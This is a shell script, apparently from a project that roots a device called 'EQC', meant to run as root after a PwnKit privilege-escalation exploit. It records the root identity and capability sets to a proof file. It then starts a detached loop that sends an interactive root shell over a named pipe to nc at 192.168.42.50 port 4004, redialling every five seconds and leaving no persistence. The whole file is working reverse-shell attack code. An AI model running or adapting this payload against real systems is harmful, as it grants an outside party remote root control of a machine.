#!/bin/sh
# root-channel.sh — executed by PwnKit as /tmp/.pkroot (uid 0, full capabilities).
# Launches a transient reverse root shell that redials the phone's :4004 listener every 5 s and
# exits immediately, leaving no systemd unit and no boot persistence. Stop with: touch /tmp/.fcstop
#
# This is the direct variant used by EightThree: on the EQC the PwnKit process already has
# CapEff 0000003fffffffff, so systemd-run is not needed to obtain full capabilities.
rm -f /tmp/.fcstop 2>/dev/null
{
  echo "=== direct root-channel ==="
  id
  grep -E 'Cap(Inh|Prm|Eff|Bnd)' /proc/self/status 2>/dev/null
} > /tmp/pk_proof.txt 2>&1
chmod 666 /tmp/pk_proof.txt 2>/dev/null

setsid sh -c 'while [ ! -f /tmp/.fcstop ]; do rm -f /tmp/.fcf; mkfifo /tmp/.fcf; cat /tmp/.fcf | /bin/sh -i 2>&1 | nc 192.168.42.50 4004 > /tmp/.fcf; sleep 5; done' >/dev/null 2>&1 </dev/null &
echo "launched setsid loop pid=$!" >> /tmp/pk_proof.txt 2>&1
exit 0
